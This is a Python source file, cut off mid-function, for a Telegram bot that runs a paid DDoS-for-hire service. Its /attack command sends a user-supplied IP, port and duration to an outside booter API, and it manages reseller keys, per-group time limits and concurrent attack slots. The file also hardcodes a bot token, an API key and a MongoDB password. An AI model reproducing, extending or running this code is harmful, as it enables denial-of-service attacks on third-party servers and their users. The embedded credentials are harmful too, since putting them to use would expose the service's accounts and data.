#!/usr/bin/env python3
import telebot
import requests
import time
import threading
import json
import os
import random
import string
import re
import sys
from datetime import datetime, timedelta, timezone
from collections import defaultdict
from pymongo import MongoClient
from pymongo.errors import ServerSelectionTimeoutError, ConnectionFailure

# ========== TIMEZONE (IST) ==========
IST = timezone(timedelta(hours=5, minutes=30))

def get_current_ist():
    return datetime.now(IST)

def format_ist_time(dt):
    return dt.strftime('%d %b %Y, %I:%M:%S %p')

# ========== STYLED MESSAGE FUNCTION ==========
def styled_msg(title, content, status="info"):
    if status == "success":
        icon = "✅"
    elif status == "error":
        icon = "❌"
    elif status == "warning":
        icon = "⚠️"
    elif status == "attack":
        icon = "🔥"
    else:
        icon = "📌"
    
    msg = f"""
┌{'─' * 45}┐
│ {icon} {title:<42} │
├{'─' * 45}┤
{content}
└{'─' * 45}┘"""
    return msg

# ========== CONFIG ==========
BOT_TOKEN = "8971995233:AAF14OAt8gDtlCdFBG63jxBVcmUfoET1I6c"
ADMIN_ID = ["8487946379", "7495474613"]
API_URL = "http://app.teamc2.xyz/api/attack"
API_KEY = "W1SMH5"
MAX_CONCURRENT = 2
COOLDOWN_TIME = 30

# Blocked ports list
BLOCKED_PORTS = [443, 8700, 9031, 17500, 20000, 20001, 20002]

# ========== MONGODB CONNECTION ==========
MONGO_URI = "mongodb+srv://mkjodi28_db_user:prKhMUvSAMmWdi4K@legend.eflrcmh.mongodb.net/?retryWrites=true&w=majority&appName=LEGEND"

def connect_mongodb():
    max_retries = 5
    retry_delay = 5
    
    for attempt in range(max_retries):
        try:
            client = MongoClient(MONGO_URI, serverSelectionTimeoutMS=10000)
            client.admin.command('ping')
            print(f"✅ MongoDB Connected Successfully! (Attempt {attempt + 1})")
            return client
        except (ServerSelectionTimeoutError, ConnectionFailure) as e:
            print(f"❌ MongoDB connection attempt {attempt + 1} failed: {e}")
            if attempt < max_retries - 1:
                print(f"🔄 Retrying in {retry_delay} seconds...")
                time.sleep(retry_delay)
            else:
                print("❌ Failed to connect to MongoDB after all retries!")
                sys.exit(1)

client = connect_mongodb()
db = client["group_bot"]

users_collection = db["users"]
keys_collection = db["keys"]
groups_collection = db["groups"]
settings_collection = db["settings"]
broadcast_users_collection = db["broadcast_users"]

print(f"📅 Server Time: {format_ist_time(get_current_ist())}")

# ========== DATA STRUCTURES ==========
active_attacks = {}
cooldown = {}
maintenance_mode = False

# ========== LOAD/SAVE FUNCTIONS ==========
def load_users():
    try:
        users_data = users_collection.find_one({"_id": "users"})
        if not users_data:
            users_collection.insert_one({"_id": "users", "users": [], "resellers": []})
            return {"users": [], "resellers": []}
        return users_data
    except Exception as e:
        print(f"Error loading users: {e}")
        return {"users": [], "resellers": []}

def save_users(data):
    try:
        users_collection.update_one({"_id": "users"}, {"$set": data}, upsert=True)
    except Exception as e:
        print(f"Error saving users: {e}")

def load_keys():
    keys = {}
    try:
        for key_data in keys_collection.find():
            keys[key_data["key"]] = {
                "duration_value": key_data.get("duration_value"),
                "duration_unit": key_data.get("duration_unit"),
                "generated_by": key_data.get("generated_by"),
                "generated_at": key_data.get("generated_at"),
                "expires_at": key_data.get("expires_at"),
                "used": key_data.get("used", False),
                "used_by": key_data.get("used_by"),
                "used_at": key_data.get("used_at"),
                "group_id": key_data.get("group_id")
            }
    except Exception as e:
        print(f"Error loading keys: {e}")
    return keys

def save_keys(keys_data):
    try:
        keys_collection.delete_many({})
        for key, info in keys_data.items():
            keys_collection.insert_one({
                "key": key,
                "duration_value": info.get("duration_value"),
                "duration_unit": info.get("duration_unit"),
                "generated_by": info.get("generated_by"),
                "generated_at": info.get("generated_at"),
                "expires_at": info.get("expires_at"),
                "used": info.get("used", False),
                "used_by": info.get("used_by"),
                "used_at": info.get("used_at"),
                "group_id": info.get("group_id")
            })
    except Exception as e:
        print(f"Error saving keys: {e}")

def load_groups():
    groups = {}
    try:
        for group_data in groups_collection.find():
            groups[group_data["group_id"]] = {
                "attack_time": group_data.get("attack_time", 60),
                "added_by": group_data.get("added_by"),
                "added_at": group_data.get("added_at")
            }
    except Exception as e:
        print(f"Error loading groups: {e}")
    return groups

def save_groups(groups_data):
    try:
        groups_collection.delete_many({})
        for group_id, info in groups_data.items():
            groups_collection.insert_one({
                "group_id": group_id,
                "attack_time": info.get("attack_time"),
                "added_by": info.get("added_by"),
                "added_at": info.get("added_at")
            })
    except Exception as e:
        print(f"Error saving groups: {e}")

def load_settings():
    try:
        settings = settings_collection.find_one({"_id": "settings"})
        if not settings:
            settings_collection.insert_one({"_id": "settings", "max_concurrent": 2, "cooldown": 30})
            return {"max_concurrent": 2, "cooldown": 30}
        return settings
    except Exception as e:
        print(f"Error loading settings: {e}")
        return {"max_concurrent": 2, "cooldown": 30}

def save_settings(settings):
    try:
        settings_collection.update_one({"_id": "settings"}, {"$set": settings}, upsert=True)
    except Exception as e:
        print(f"Error saving settings: {e}")

def load_broadcast_users():
    try:
        broadcast_data = broadcast_users_collection.find_one({"_id": "broadcast_users"})
        if not broadcast_data:
            broadcast_users_collection.insert_one({"_id": "broadcast_users", "users": []})
            return {"users": []}
        return broadcast_data
    except Exception as e:
        print(f"Error loading broadcast users: {e}")
        return {"users": []}

def save_broadcast_users(data):
    try:
        broadcast_users_collection.update_one({"_id": "broadcast_users"}, {"$set": data}, upsert=True)
    except Exception as e:
        print(f"Error saving broadcast users: {e}")

# ========== LOAD DATA ==========
users_data = load_users()
users = users_data["users"]
resellers = users_data.get("resellers", [])
keys_data = load_keys()
groups = load_groups()
settings = load_settings()
broadcast_data = load_broadcast_users()
broadcast_users = broadcast_data.get("users", [])

MAX_CONCURRENT = settings.get("max_concurrent", 2)
COOLDOWN_TIME = settings.get("cooldown", 30)

def create_bot():
    max_retries = 3
    for attempt in range(max_retries):
        try:
            bot = telebot.TeleBot(BOT_TOKEN, threaded=False)
            bot_info = bot.get_me()
            print(f"✅ Bot connected: @{bot_info.username}")
            return bot
        except Exception as e:
            print(f"❌ Bot connection attempt {attempt + 1} failed: {e}")
            if attempt < max_retries - 1:
                time.sleep(3)
            else:
                print("❌ Failed to connect bot!")
                sys.exit(1)

bot = create_bot()

# ========== HELPER FUNCTIONS ==========
def check_maintenance():
    return maintenance_mode

def generate_key():
    return ''.join(random.choices(string.ascii_uppercase + string.digits, k=16))

def parse_duration(duration_str):
    duration_str = duration_str.lower().strip()
    if duration_str.isdigit():
        return int(duration_str), "day"
    if duration_str.endswith('h'):
        hours = duration_str.replace('h', '')
        if hours.isdigit():
            return int(hours), "hour"
    if duration_str.endswith('d'):
        days = duration_str.replace('d', '')
        if days.isdigit():
            return int(days), "day"
    return None, None

def get_expiry_date(value, unit):
    now_ist = get_current_ist()
    if unit == "hour":
        return now_ist + timedelta(hours=value)
    else:
        return now_ist + timedelta(days=value)

def format_duration(value, unit):
    if unit == "hour":
        return f"{value} Hour(s)"
    return f"{value} Day(s)"

def get_total_active_count():
    now = time.time()
    for attack_id, info in list(active_attacks.items()):
        if now >= info["finish_time"]:
            del active_attacks[attack_id]
    return len(active_attacks)

def check_active_attack_by_target(ip, port):
    target_key = f"{ip}:{port}"
    now = time.time()
    for attack_id, attack_info in list(active_attacks.items()):
        if attack_info["target_key"] == target_key:
            if now < attack_info["finish_time"]:
                return attack_info
            else:
                del active_attacks[attack_id]
                return None
    return None

def check_user_group_expiry(user_id, group_id):
    """Check if user has valid key for this specific group"""
    now = time.time()
    for key, info in keys_data.items():
        if info.get("used_by") == user_id and info.get("group_id") == group_id and info.get("used") == True and now < info["expires_at"]:
            return True
    return False

def validate_ip(ip):
    pattern = r'^(\d{1,3}\.){3}\d{1,3}$'
    if re.match(pattern, ip):
        parts = ip.split('.')
        for part in parts:
            if int(part) < 0 or int(part) > 255:
                return False
        return True
    return False

def send_attack_to_api(ip, port, duration, chat_id, bot_instance):
    try:
        api_params = {
            "api_key": API_KEY,
            "target": ip,
            "port": port,
            "time": duration,
            "concurrent": 1
        }
        response = requests.get(API_URL, params=api_params, timeout=15)
        
        if response.status_code == 200:
            time.sleep(duration)
            finish_time = format_ist_time(get_current_ist())
            msg = styled_msg("ATTACK FINISHED", f"│ 🎯 Target: {ip}:{port}\n│ ⏱️ Duration: {duration}s\n│ 📅 Finished: {finish_time}\n│ 🔄 Restart your game!", "success")
            bot_instance.send_message(chat_id, msg)
            return True
        else:
            msg = styled_msg("ATTACK FAILED", f"│ 🎯 Target: {ip}:{port}\n│ 📡 Status: {response.status_code}\n│ 💡 Try again later!", "error")
            bot_instance.send_message(chat_id, msg)
            return False
    except Exception as e:
        msg = styled_msg("ATTACK STARTED", f"│ 🎯 Target: {ip}:{port}\n│ ⏱️ Duration: {duration}s\n│ ⚡ Status: Attack in progress\n│ 💡 Attack will run for {duration}s", "attack")
        bot_instance.send_message(chat_id, msg)
        time.sleep(duration)
        finish_time = format_ist_time(get_current_ist())
        msg2 = styled_msg("ATTACK FINISHED", f"│ 🎯 Target: {ip}:{port}\n│ ⏱️ Duration: {duration}s\n│ 📅 Finished: {finish_time}", "success")
        bot_instance.send_message(chat_id, msg2)
        return True

# ========== CLEANUP THREADS ==========
def cleanup_expired_keys():
    while True:
        time.sleep(60)
        now = time.time()
        
        expired_keys = []
        for key, info in keys_data.items():
            if info.get("used", False) and now > info["expires_at"]:
                expired_keys.append(key)
        for key in expired_keys:
            del keys_data[key]
        if expired_keys:
            save_keys(keys_data)
            print(f"✅ Expired {len(expired_keys)} keys")

expiry_cleanup_thread = threading.Thread(target=cleanup_expired_keys, daemon=True)
expiry_cleanup_thread.start()

def attack_cleanup():
    while True:
        time.sleep(5)
        now = time.time()
        for attack_id, info in list(active_attacks.items()):
            if now >= info["finish_time"]:
                del active_attacks[attack_id]

attack_cleanup_thread = threading.Thread(target=attack_cleanup, daemon=True)
attack_cleanup_thread.start()

# ========== MAIN BOT COMMANDS (ONLY GROUP) ==========
@bot.message_handler(commands=['start'])
def start(msg):
    uid = str(msg.chat.id)
    chat_type = msg.chat.type
    current_time = format_ist_time(get_current_ist())
    
    # ONLY GROUPS CAN USE THIS BOT
    if chat_type not in ["group", "supergroup"]:
        bot.reply_to(msg, styled_msg("ERROR", "│ ❌ This bot works ONLY in GROUPS!\n│ Add this bot to a group to use it.", "error"))
        return
    
    if uid not in broadcast_users:
        broadcast_users.append(uid)
        broadcast_data["users"] = broadcast_users
        save_broadcast_users(broadcast_data)
    
    if check_maintenance():
        bot.reply_to(msg, styled_msg("MAINTENANCE MODE", "│ 🔧 Bot is under maintenance!\n│ ⏳ Please try again later.", "warning"))
        return
    
    group_id = str(msg.chat.id)
    attack_time = groups.get(group_id, {}).get("attack_time", None)
    
    if attack_time is not None and attack_time > 0:
        content = f"│ 🔑 GROUP ATTACK BOT\n│\n│ ⚡ Max Attack Time: {attack_time}s\n│ 📅 {current_time}\n│\n│ 📝 To attack in this group:\n│ 1. Get a group key from owner\n│ 2. Use /redeem KEY\n│ 3. Then use /attack IP PORT TIME\n│\n│ ⚠️ Note: Each user needs their own key!"
        bot.reply_to(msg, styled_msg("GROUP BOT ACTIVE", content, "attack"))
    else:
        bot.reply_to(msg, styled_msg("GROUP NOT CONFIGURED", "│ ❌ This group is not configured!\n│ 📞 Contact Owner to configure group", "error"))

@bot.message_handler(commands=['addgroup'])
def add_group(msg):
    uid = str(msg.chat.id)
    chat_type = msg.chat.type
    
    if chat_type != "private":
        bot.reply_to(msg, "❌ This command only works in private chat with bot!")
        return
    
    if uid not in ADMIN_ID:
        bot.reply_to(msg, styled_msg("ACCESS DENIED", "│ ❌ Owner only!", "error"))
        return
    
    args = msg.text.split()
    if len(args) != 3:
        bot.reply_to(msg, "⚠️ Usage: /addgroup GROUP_ID TIME\n📌 Example: /addgroup -100123456789 60\n⏱️ Time: 10 to 300 seconds")
        return
    
    group_id = args[1]
    try:
        attack_time = int(args[2])
        if attack_time < 10 or attack_time > 300:
            bot.reply_to(msg, "❌ Attack time must be 10-300 seconds!")
            return
    except:
        bot.reply_to(msg, "❌ Invalid time! Use numbers only (10 to 300)")
        return
    
    groups[group_id] = {"attack_time": attack_time, "added_by": uid, "added_at": time.time()}
    save_groups(groups)
    
    bot.reply_to(msg, f"✅ GROUP CONFIGURED!\n👥 Group ID: {group_id}\n⏱️ Max Attack Time: {attack_time}s\n\n📝 Each user needs their own group key to attack here!\nUse /genkey {group_id} 1d to generate keys for this group")

@bot.message_handler(commands=['removegroup'])
def remove_group_cmd(msg):
    uid = str(msg.chat.id)
    chat_type = msg.chat.type
    
    if chat_type != "private":
        bot.reply_to(msg, "❌ This command only works in private chat with bot!")
        return
    
    if uid not in ADMIN_ID:
        bot.reply_to(msg, styled_msg("ACCESS DENIED", "│ ❌ Owner only!", "error"))
        return
    
    args = msg.text.split()
    if len(args) != 2:
        bot.reply_to(msg, "⚠️ Usage: /removegroup GROUP_ID")
        return
    
    group_id = args[1]
    if group_id in groups:
        del groups[group_id]
        save_groups(groups)
        bot.reply_to(msg, f"✅ GROUP REMOVED!\n👥 Group ID: {group_id}")
    else:
        bot.reply_to(msg, "❌ Group not found!")

@bot.message_handler(commands=['allgroups'])
def all_groups(msg):
    uid = str(msg.chat.id)
    chat_type = msg.chat.type
    
    if chat_type != "private":
        bot.reply_to(msg, "❌ This command only works in private chat with bot!")
        return
    
    if uid not in ADMIN_ID:
        bot.reply_to(msg, styled_msg("ACCESS DENIED", "│ ❌ Owner only!", "error"))
        return
    
    group_list = []
    for group_id, info in groups.items():
        group_list.append(f"👥 {group_id}\n   ⏱️ Max Time: {info['attack_time']}s\n   👑 {info['added_by']}")
    
    if group_list:
        bot.reply_to(msg, f"📋 ALL CONFIGURED GROUPS:\n\n" + "\n\n".join(group_list) + f"\n\nTotal: {len(groups)}\n\n📝 Each user needs their own group key to attack in these groups!")
    else:
        bot.reply_to(msg, "📋 No groups configured yet!")

@bot.message_handler(commands=['genkey'])
def genkey(msg):
    uid = str(msg.chat.id)
    chat_type = msg.chat.type
    
    if chat_type != "private":
        bot.reply_to(msg, "❌ This command only works in private chat with bot!")
        return
    
    if uid not in ADMIN_ID and uid not in resellers:
        bot.reply_to(msg, styled_msg("ACCESS DENIED", "│ ❌ Admin or Reseller only!", "error"))
        return
    
    args = msg.text.split()
    if len(args) != 3:
        bot.reply_to(msg, "⚠️ Usage: /genkey GROUP_ID 1d\n📌 Example: /genkey -100123456789 1d\n📌 Example: /genkey -100123456789 5h")
        return
    
    group_id = args[1]
    duration_str = args[2]
    
    # Check if group exists
    if group_id not in groups:
        bot.reply_to(msg, f"❌ Group {group_id} is not configured!\nUse /addgroup first.")
        return
    
    value, unit = parse_duration(duration_str)
    if value is None:
        bot.reply_to(msg, "❌ Invalid duration! Use 1d or 5h")
        return
    
    key = generate_key()
    expires_at = get_expiry_date(value, unit)
    keys_data[key] = {
        "duration_value": value, 
        "duration_unit": unit, 
        "generated_by": uid, 
        "generated_at": time.time(), 
        "expires_at": expires_at.timestamp(), 
        "used": False,
        "group_id": group_id
    }
    save_keys(keys_data)
    expiry_str = expires_at.strftime('%d %b %Y, %I:%M %p')
    
    # Send key as code block so it's easily copyable
    bot.reply_to(msg, f"🔑 KEY: `{key}`\n\n📌 Group: {group_id}\n⏰ Duration: {format_duration(value, unit)}\n📅 Expires: {expiry_str}", parse_mode="Markdown")

@bot.message_handler(commands=['bulk'])
def bulk(msg):
    uid = str(msg.chat.id)
    chat_type = msg.chat.type
    
    if chat_type != "private":
        bot.reply_to(msg, "❌ This command only works in private chat with bot!")
        return
    
    if uid not in ADMIN_ID and uid not in resellers:
        bot.reply_to(msg, styled_msg("ACCESS DENIED", "│ ❌ Admin or Reseller only!", "error"))
        return
    
    args = msg.text.split()
    if len(args) != 4:
        bot.reply_to(msg, "⚠️ Usage: /bulk GROUP_ID 1d 10\n📌 Example: /bulk -100123456789 1d 10\n📌 10 = number of keys")
        return
    
    group_id = args[1]
    duration_str = args[2]
    try:
        count = int(args[3])
        if count < 1 or count > 100:
            bot.reply_to(msg, "❌ Number of keys must be between 1 and 100!")
            return
    except:
        bot.reply_to(msg, "❌ Invalid number!")
        return
    
    # Check if group exists
    if group_id not in groups:
        bot.reply_to(msg, f"❌ Group {group_id} is not configured!\nUse /addgroup first.")
        return
    
    value, unit = parse_duration(duration_str)
    if value is None:
        bot.reply_to(msg, "❌ Invalid duration! Use 1d or 5h")
        return
    
    keys = []
    for _ in range(count):
        key = generate_key()
        expires_at = get_expiry_date(value, unit)
        keys_data[key] = {
            "duration_value": value, 
            "duration_unit": unit, 
            "generated_by": uid, 
            "generated_at": time.time(), 
            "expires_at": expires_at.timestamp(), 
            "used": False,
            "group_id": group_id
        }
        keys.append(key)
    save_keys(keys_data)
    
    keys_text = "\n".join([f"`{k}`" for k in keys])
    expiry_str = expires_at.strftime('%d %b %Y, %I:%M %p')
    bot.reply_to(msg, f"🔑 KEYS GENERATED:\n\n{keys_text}\n\n📌 Group: {group_id}\n⏰ Duration: {format_duration(value, unit)}\n📅 Expires: {expiry_str}", parse_mode="Markdown")

@bot.message_handler(commands=['removekey'])
def remove_key(msg):
    uid = str(msg.chat.id)
    chat_type = msg.chat.type
    
    if chat_type != "private":
        bot.reply_to(msg, "❌ This command only works in private chat with bot!")
        return
    
    if uid not in ADMIN_ID:
        bot.reply_to(msg, styled_msg("ACCESS DENIED", "│ ❌ Owner only!", "error"))
        return
    
    args = msg.text.split()
    if len(args) != 2:
        bot.reply_to(msg, "⚠️ Usage: /removekey KEY")
        return
    
    key = args[1]
    if key in keys_data:
        del keys_data[key]
        save_keys(keys_data)
        bot.reply_to(msg, f"✅ KEY REMOVED!\n🔑 Key: `{key}`", parse_mode="Markdown")
    else:
        bot.reply_to(msg, "❌ Key not found!")

@bot.message_handler(commands=['mykeys'])
def mykeys(msg):
    uid = str(msg.chat.id)
    chat_type = msg.chat.type
    
    if chat_type != "private":
        bot.reply_to(msg, "❌ This command only works in private chat with bot!")
        return
    
    if uid not in ADMIN_ID and uid not in resellers:
        bot.reply_to(msg, styled_msg("ACCESS DENIED", "│ ❌ Unauthorized!", "error"))
        return
    
    my_keys = []
    for key, info in keys_data.items():
        if info.get("generated_by") == uid and not info.get("used", False):
            expires = datetime.fromtimestamp(info["expires_at"]).strftime('%d %b %Y, %I:%M %p')
            my_keys.append(f"🔑 `{key}`\n   📌 Group: {info['group_id']}\n   ⏰ {format_duration(info['duration_value'], info['duration_unit'])}\n   📅 Expires: {expires}")
    
    if my_keys:
        bot.reply_to(msg, "📋 YOUR GENERATED KEYS:\n\n" + "\n\n".join(my_keys), parse_mode="Markdown")
    else:
        bot.reply_to(msg, "📋 No keys generated yet!")

@bot.message_handler(commands=['redeem'])
def redeem(msg):
    uid = str(msg.chat.id)
    chat_type = msg.chat.type
    
    if check_maintenance():
        bot.reply_to(msg, styled_msg("MAINTENANCE MODE", "│ 🔧 Bot is under maintenance!", "warning"))
        return
    
    # ONLY WORKS IN GROUPS
    if chat_type not in ["group", "supergroup"]:
        bot.reply_to(msg, "❌ /redeem command only works in GROUPS!")
        return
    
    group_id = str(msg.chat.id)
    
    # Check if group is configured
    if group_id not in groups:
        bot.reply_to(msg, styled_msg("GROUP NOT CONFIGURED", "│ ❌ This group is not configured!\n│ 📞 Contact Owner", "error"))
        return
    
    args = msg.text.split()
    if len(args) != 2:
        bot.reply_to(msg, "⚠️ Usage: /redeem KEY")
        return
    
    key = args[1]
    
    if key not in keys_data:
        bot.reply_to(msg, "❌ Invalid key!")
        return
    
    key_info = keys_data[key]
    
    # Check if key is for this group
    if key_info.get("group_id") != group_id:
        bot.reply_to(msg, f"❌ This key is not for this group!\nThis key is for group: {key_info.get('group_id')}")
        return
    
    if key_info.get("used", False):
        bot.reply_to(msg, "❌ Key already used by someone else!")
        return
    
    if time.time() > key_info["expires_at"]:
        bot.reply_to(msg, "❌ Key expired!")
        del keys_data[key]
        save_keys(keys_data)
        return
    
    # Mark key as used by THIS SPECIFIC USER
    keys_data[key]["used"] = True
    keys_data[key]["used_at"] = time.time()
    keys_data[key]["used_by"] = uid
    save_keys(keys_data)
    
    expiry_str = datetime.fromtimestamp(key_info['expires_at']).strftime('%d %b %Y, %I:%M %p')
    max_time = groups[group_id].get("attack_time", 60)
    
    bot.reply_to(msg, f"✅ GROUP ACCESS GRANTED!\n👤 User: {uid}\n⏰ Duration: {format_duration(key_info['duration_value'], key_info['duration_unit'])}\n📅 Expires: {expiry_str}\n⚡ Max Attack Time: {max_time}s\n\nNow YOU can attack in this group using /attack command\n⚠️ Other users need their own keys!")

@bot.message_handler(commands=['attack'])
def attack(msg):
    uid = str(msg.chat.id)
    chat_type = msg.chat.type
    
    if check_maintenance():
        bot.reply_to(msg, styled_msg("MAINTENANCE MODE", "│ 🔧 Bot is under maintenance!", "warning"))
        return
    
    # ONLY WORKS IN GROUPS
    if chat_type not in ["group", "supergroup"]:
        bot.reply_to(msg, "❌ Attack command only works in GROUPS!")
        return
    
    group_id = str(msg.chat.id)
    
    # Check if group is configured
    if group_id not in groups:
        bot.reply_to(msg, styled_msg("GROUP NOT CONFIGURED", "│ ❌ This group is not configured!\n│ 📞 Contact Owner", "error"))
        return
    
    max_time_limit = groups[group_id].get("attack_time", 0)
    
    # Check if THIS SPECIFIC USER has group access
    if not check_user_group_expiry(uid, group_id):
        bot.reply_to(msg, styled_msg("GROUP ACCESS REQUIRED", f"│ 🔑 You don't have active group access!\n│\n│ Use /redeem KEY to get YOUR OWN access\n│\n│ ⚡ Max Attack Time: {max_time_limit}s\n│\n│ ⚠️ Note: Each user needs their own key!", "warning"))
        return
    
    args = msg.text.split()
    if len(args) != 4:
        bot.reply_to(msg, f"❌ Usage: /attack IP PORT TIME\n📌 Example: /attack 20.4.57.28 17837 60\n⏱️ Max Time Allowed: {max_time_limit}s")
        return
    
    ip, port, duration = args[1], args[2], args[3]
    
    if not validate_ip(ip):
        bot.reply_to(msg, "❌ Invalid IP address!")
        return
    
    try:
        port = int(port)
        if port in BLOCKED_PORTS:
            blocked_ports_str = ", ".join(map(str, BLOCKED_PORTS))
            bot.reply_to(msg, f"🚫 Blocked Port: {port}\n❌ Please enter correct port.\n\n📋 Allowed Ports: All except {blocked_ports_str}")
            return
        if port < 1 or port > 65535:
            bot.reply_to(msg, "❌ Port must be between 1 and 65535!")
            return
        duration = int(duration)
        if duration < 10 or duration > max_time_limit:
            bot.reply_to(msg, f"❌ Duration must be 10-{max_time_limit} seconds for this group!")
            return
    except:
        bot.reply_to(msg, "❌ Invalid port or time!")
        return
    
    total_active = get_total_active_count()
    if total_active >= MAX_CONCURRENT:
        bot.reply_to(msg, f"❌ GLOBAL LIMIT REACHED!\n🌐 Total active attacks: {total_active}/{MAX_CONCURRENT}\n💡 Wait for an attack to finish.")
        return
    
    existing_attack = check_active_attack_by_target(ip, port)
    if existing_attack:
        remaining = int(existing_attack["finish_time"] - time.time())
        bot.reply_to(msg, f"❌ TARGET UNDER ATTACK!\n\n🎯 {ip}:{port} already being attacked\n👤 By: {existing_attack['user']}\n⏰ Finishes in: {remaining}s")
        return
    
    attack_id = f"{uid}_{int(time.time())}_{random.randint(1000, 9999)}"
    target_key = f"{ip}:{port}"
    finish_time = time.time() + duration
    
    active_attacks[attack_id] = {
        "user": uid,
        "finish_time": finish_time,
        "ip": ip,
        "port": port,
        "target_key": target_key,
        "start_time": time.time()
    }
    
    new_total = get_total_active_count()
    current_time = format_ist_time(get_current_ist())
    
    content = f"│ 🎯 Target: {ip}:{port}\n│ ⏱️ Duration: {duration}s\n│ ⚡ Method: UDP (Auto)\n│ 📅 Time: {current_time}\n│ 🌐 Global Active: {new_total}/{MAX_CONCURRENT}\n│ 🔄 Group Attack Sending to API..."
    bot.reply_to(msg, styled_msg("🔥 ATTACK LAUNCHED 🔥", content, "attack"))
    
    def run():
        send_attack_to_api(ip, port, duration, msg.chat.id, bot)
        if attack_id in active_attacks:
            del active_attacks[attack_id]
    
    threading.Thread(target=run).start()

@bot.message_handler(commands=['status'])
def status(msg):
    uid = str(msg.chat.id)
    chat_type = msg.chat.type
    
    if check_maintenance():
        bot.reply_to(msg, styled_msg("MAINTENANCE MODE", "│ 🔧 Bot is under maintenance!", "warning"))
        return
    
    # ONLY WORKS IN GROUPS
    if chat_type not in ["group", "supergroup"]:
        bot.reply_to(msg, "❌ Status command only works in GROUPS!")
        return
    
    group_id = str(msg.chat.id)
    
    # Check if user has group access
    if not check_user_group_expiry(uid, group_id):
        bot.reply_to(msg, styled_msg("UNAUTHORIZED", "│ ❌ You don't have group access!\n│ Use /redeem KEY to get YOUR OWN access", "error"))
        return
    
    now = time.time()
    slots = []
    for attack_id, info in active_attacks.items():
        if now < info["finish_time"]:
            remaining = int(info["finish_time"] - now)
            mins = remaining // 60
            secs = remaining % 60
            time_str = f"{mins}m {secs}s" if mins > 0 else f"{secs}s"
            slots.append(f"❌ BUSY\n    🎯 {info['target_key']}\n    👤 {info['user']}\n    ⏰ {time_str} left")
    
    status_msg = f"📊 ATTACK STATUS\n📅 {format_ist_time(get_current_ist())}\n\n"
    
    for i in range(MAX_CONCURRENT):
        if i < len(slots):
            status_msg += slots[i] + "\n\n"
        else:
            status_msg += f"✅ SLOT {i+1}: FREE\n    💡 Ready for attack\n\n"
    
    status_msg += f"📊 TOTAL ACTIVE: {len(slots)}/{MAX_CONCURRENT}\n"
    status_msg += f"🌐 GLOBAL ACTIVE: {get_total_active_count()}/{MAX_CONCURRENT}"
    
    bot.reply_to(msg, status_msg)

@bot.message_handler(commands=['cooldown'])
def cooldown_cmd(msg):
    bot.reply_to(msg, "✅ Group attacks have no cooldown!")

@bot.message_handler(commands=['setcooldown'])
def set_cooldown(msg):
    uid = str(msg.chat.id)
    chat_type = msg.chat.type
    
    if chat_type != "private":
        bot.reply_to(msg, "❌ This command only works in private chat with bot!")
        return
    
    if uid not in ADMIN_ID:
        bot.reply_to(msg, styled_msg("ACCESS DENIED", "│ ❌ Owner only!", "error"))
        return
    
    args = msg.text.split()
    if len(args) != 2:
        bot.reply_to(msg, "⚠️ Usage: /setcooldown 1-300\n📌 Example: /setcooldown 60")
        return
    
    try:
        new_cooldown = int(args[1])
        if new_cooldown < 1 or new_cooldown > 300:
            bot.reply_to(msg, "❌ Value must be between 1 and 300 seconds!")
            return
    except:
        bot.reply_to(msg, "❌ Invalid number!")
        return
    
    global COOLDOWN_TIME
    COOLDOWN_TIME = new_cooldown
    settings["cooldown"] = new_cooldown
    save_settings(settings)
    
    bot.reply_to(msg, f"✅ COOLDOWN UPDATED!\n\n⏳ New Cooldown: {COOLDOWN_TIME}s")

@bot.message_handler(commands=['setmax'])
def set_max_concurrent(msg):
    uid = str(msg.chat.id)
    chat_type = msg.chat.type
    
    if chat_type != "private":
        bot.reply_to(msg, "❌ This command only works in private chat with bot!")
        return
    
    if uid not in ADMIN_ID:
        bot.reply_to(msg, styled_msg("ACCESS DENIED", "│ ❌ Owner only!", "error"))
        return
    
    args = msg.text.split()
    if len(args) != 2:
        bot.reply_to(msg, "⚠️ Usage: /setmax 1-100\n📌 Example: /setmax 5")
        return
    
    try:
        new_max = int(args[1])
        if new_max < 1 or new_max > 100:
            bot.reply_to(msg, "❌ Value must be between 1 and 100!")
            return
    except:
        bot.reply_to(msg, "❌ Invalid number!")
        return
    
    global MAX_CONCURRENT
    MAX_CONCURRENT = new_max
    settings["max_concurrent"] = new_max
    save_settings(settings)
    
    bot.reply_to(msg, f"✅ GLOBAL CONCURRENT UPDATED!\n\n⚡ New Value: {MAX_CONCURRENT}")

@bot.message_handler(commands=['broadcast'])
def broadcast(msg):
    uid = str(msg.chat.id)
    chat_type = msg.chat.type
    
    if chat_type != "private":
        bot.reply_to(msg, "❌ This command only works in private chat with bot!")
        return
    
    if uid not in ADMIN_ID:
        bot.reply_to(msg, styled_msg("ACCESS DENIED", "│ ❌ Owner only!", "error"))
        return
    
    all_broadcast_users = [u for u in broadcast_users]
    
    if msg.reply_to_message:
        success_count = 0
        fail_count = 0
        caption = msg.text.split(maxsplit=1)[1] if len(msg.text.split(maxsplit=1)) > 1 else ""
        
        for user in all_broadcast_users:
            try:
                if msg.reply_to_message.photo:
                    bot.send_photo(user, msg.reply_to_message.photo[-1].file_id, caption=caption)
                elif msg.reply_to_message.video:
                    bot.send_video(user, msg.reply_to_message.video.file_id, caption=caption)
                else:
                    bot.send_message(user, caption)
                success_count += 1
            except:
                fail_count += 1
        
        bot.reply_to(msg, f"✅ BROADCAST SENT!\n✅ Success: {success_count} users\n❌ Failed: {fail_count} users")
    else:
        args = msg.text.split(maxsplit=1)
        if len(args) != 2:
            bot.reply_to(msg, "⚠️ Usage: /broadcast MESSAGE\n💡 Or reply to a photo/video with caption")
            return
        
        message = args[1]
        
        success_count = 0
        fail_count = 0
        
        for user in all_broadcast_users:
            try:
                bot.send_message(user, f"📢 BROADCAST MESSAGE 📢\n\n{message}")
                success_count += 1
            except:
                fail_count += 1
        
        bot.reply_to(msg, f"✅ BROADCAST SENT!\n✅ Success: {success_count} users\n❌ Failed: {fail_count} users")

@bot.message_handler(commands=['stopattack'])
def stop_attack(msg):
    uid = str(msg.chat.id)
    chat_type = msg.chat.type
    
    if chat_type != "private":
        bot.reply_to(msg, "❌ This command only works in private chat with bot!")
        return
    
    if uid not in ADMIN_ID:
        bot.reply_to(msg, styled_msg("ACCESS DENIED", "│ ❌ Owner only!", "error"))
        return
    
    args = msg.text.split()
    if len(args) != 2:
        bot.reply_to(msg, "⚠️ Usage: /stopattack IP:PORT")
        return
    
    target = args[1]
    
    stopped = False
    for attack_id, info in list(active_attacks.items()):
        if info["target_key"] == target:
            del active_attacks[attack_id]
            stopped = True
            bot.reply_to(msg, f"✅ ATTACK STOPPED!\n🎯 Target: {target}\n👤 Attacker: {info['user']}")
            try:
